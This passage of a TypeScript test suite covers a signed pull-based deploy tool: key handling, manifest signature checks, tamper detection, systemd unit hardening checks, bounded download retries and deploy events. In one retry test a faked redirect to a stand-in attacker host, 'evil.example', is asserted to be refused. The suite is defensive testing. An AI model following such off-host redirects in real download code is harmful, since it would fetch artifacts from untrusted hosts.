  assert.equal(keygen.status, 0, keygen.stderr)
  assert.equal(render.status, 0, render.stderr)
  assert.equal(killed.status, 3, killed.stderr)
  assert.match(killed.stderr, /killed: kill switch on \(global\).*release config is missing; failing closed/)
  assert.equal(badCfg.status, 2)
  assert.equal(nonsense.status, 2)
  assert.equal(noKey.status, 2, 'no key, no pack')
  assert.equal(doc.status, 0, doc.stderr)
  assert.match(doc.stdout, /kamal-proxy\s+INSTALLED\s+kamal-proxy v0\.9\.0/)
  assert.match(doc.stdout, /caddy\s+BROKEN/)
  assert.equal(docBroken.status, 1)
  assert.match(docBroken.stderr, /required but not INSTALLED: caddy/)
  const priv = readFileSync(join(dir, 'keys', 'release.key'), 'utf8')
  assert.equal(statSync(join(dir, 'keys', 'release.key')).mode & 0o777, 0o600)
  assert.ok(!keygen.stdout.includes('PRIVATE KEY') && !keygen.stdout.includes(priv.split('\n')[1] ?? 'x'), 'keygen never prints the private key')
  const unit = join(dir, 'rendered', 'systemd', 'acme-web-pull-deploy.service')
  writeFileSync(join(dir, 'release-config.json'), releaseConfig({ global: false, backends: [], brands: [] }))
  mkdirSync(join(dir, 'srv', 'releases'), { recursive: true })
  writeFileSync(join(dir, 'srv', '.deploy.lock'), `${process.pid}\n`)
  const [pack, renderDup, valOk, locked] = await Promise.all([
    runTsAsync('packages/deploy/pull-deploy.ts', ['pack', '--dir', join(dir, 'dist'), '--out', join(dir, 'out'), '--app', 'acme-web', '--version', '2.0.0', '--commit', commitFor('cli'), '--repo', 'acme/web', '--tag', 'v2.0.0', '--sign-key-env', 'RELEASE_SIGNING_KEY'], { env: { RELEASE_SIGNING_KEY: priv } }),
    runTsAsync('packages/deploy/pull-deploy.ts', ['render', '--config', cfgFile, '--out', join(dir, 'rendered')]),
    runTsAsync('packages/deploy/pull-deploy.ts', ['validate', '--unit', unit]),
    runTsAsync('packages/deploy/pull-deploy.ts', ['poll', '--config', cfgFile]),
  ])
  assert.equal(pack.status, 0, pack.stderr)
  assert.equal(renderDup.status, 1, 'render never overwrites')
  assert.equal(valOk.status, 0)
  assert.equal(locked.status, 75)
  const art = join(dir, 'out', 'acme-web-2.0.0.tar.gz')
  const verifyArgs = ['verify', '--manifest', join(dir, 'out', 'manifest.json'), '--sig', join(dir, 'out', 'manifest.json.sig'), '--pubkey', join(dir, 'keys', 'release.pub'), '--artifact', art, '--allow', 'acme/web']
  writeFileSync(unit, readFileSync(unit, 'utf8').replace('NoNewPrivileges=yes\n', ''))
  const [ok1, wrongPin, badUnit] = await Promise.all([
    runTsAsync('packages/deploy/pull-deploy.ts', verifyArgs),
    runTsAsync('packages/deploy/pull-deploy.ts', [...verifyArgs, '--expect-sha256', 'a'.repeat(64)]),
    runTsAsync('packages/deploy/pull-deploy.ts', ['validate', '--unit', unit]),
  ])
  assert.equal(ok1.status, 0, ok1.stderr)
  assert.match(ok1.stdout, /verified acme-web 2\.0\.0: signature ok/)
  assert.equal(wrongPin.status, 1)
  assert.equal(badUnit.status, 1)
  assert.match(badUnit.stderr, /REFUSED acme-web-pull-deploy.service: NoNewPrivileges=yes required/)
  const bytes = readFileSync(art); bytes[20] = (bytes[20] ?? 0) ^ 1; writeFileSync(art, bytes)
  const tampered = await runTsAsync('packages/deploy/pull-deploy.ts', verifyArgs)
  assert.equal(tampered.status, 1)
  assert.match(tampered.stderr, /REJECTED SHA-256 mismatch/)
})

test('fetchWithRetry: a 5xx blip is retried through retry() (bounded), a refusal is a verdict and never retried', async () => {
  const url = 'https://github.com/acme/web/releases/download/v1.0.0/a.tgz'
  const sleeps: number[] = []
  const sleep = (ms: number): Promise<void> => { sleeps.push(ms); return Promise.resolve() }
  let calls = 0
  const flaky: pd.FetchLike = async () => { calls++; return calls < 3 ? new Response('busy', { status: 503 }) : new Response('artifact-bytes', { status: 200 }) }
  assert.equal(Buffer.from(await pd.fetchWithRetry(url, 100, flaky, sleep, () => 0.5)).toString(), 'artifact-bytes')
  assert.deepEqual([calls, sleeps.length], [3, 2], 'two 503s, two jittered waits, then the bytes')
  calls = 0
  const down: pd.FetchLike = async () => { calls++; return new Response('down', { status: 502 }) }
  await assert.rejects(pd.fetchWithRetry(url, 100, down, sleep, () => 0.5), /HTTP 502/)
  assert.equal(calls, 4, 'at most 4 attempts: never a download storm')
  const refusals: Array<[string, () => Response]> = [
    ['oversize', () => new Response('y'.repeat(101), { status: 200 })],
    ['404', () => new Response('', { status: 404 })],
    ['off-host redirect', () => new Response(null, { status: 302, headers: { location: 'https://evil.example/x' } })],
  ]
  for (const [why, res] of refusals) {
    calls = 0
    await assert.rejects(pd.fetchWithRetry(url, 100, async () => { calls++; return res() }, sleep, () => 0.5))
    assert.equal(calls, 1, `${why}: a refusal is fatal at once`)
  }
})

test('withDeployEvent: one wide event per poll, failed when the exit is not 0, emitted even when the work throws', async () => {
  const cfg = cfgOf()
  const events: { name: string; outcome: string; fields: Readonly<Record<string, unknown>> }[] = []
  let t = 0
  const now = (): number => (t += 5)
  const r = await pd.withDeployEvent('deploy.poll', cfg, now, (e) => { events.push(e) }, async () => ({ outcome: 'up-to-date', exit: 0, detail: '1.0.0 is live', version: '1.0.0' }))
  assert.equal(r.outcome, 'up-to-date')
  await pd.withDeployEvent('deploy.rollback', cfg, now, (e) => { events.push(e) }, async () => ({ outcome: 'failed-health', exit: 1, detail: 'not healthy', version: '2.0.0' }))
  await assert.rejects(pd.withDeployEvent('deploy.poll', cfg, now, (e) => { events.push(e) }, async () => { throw new Error('disk full') }), /disk full/)
  assert.deepEqual(events.map((e) => [e.name, e.outcome, e.fields['app'], e.fields['exit'] ?? null]), [['deploy.poll', 'ok', 'acme-web', 0], ['deploy.rollback', 'error', 'acme-web', 1], ['deploy.poll', 'error', 'acme-web', null]])
  assert.equal(events[2]?.fields['error.message'], 'disk full')
})
}

describe('pull-deploy', { concurrency: true }, () => {
  registerE2eTests()
  registerUnitTests()
  registerInfraTests()
})
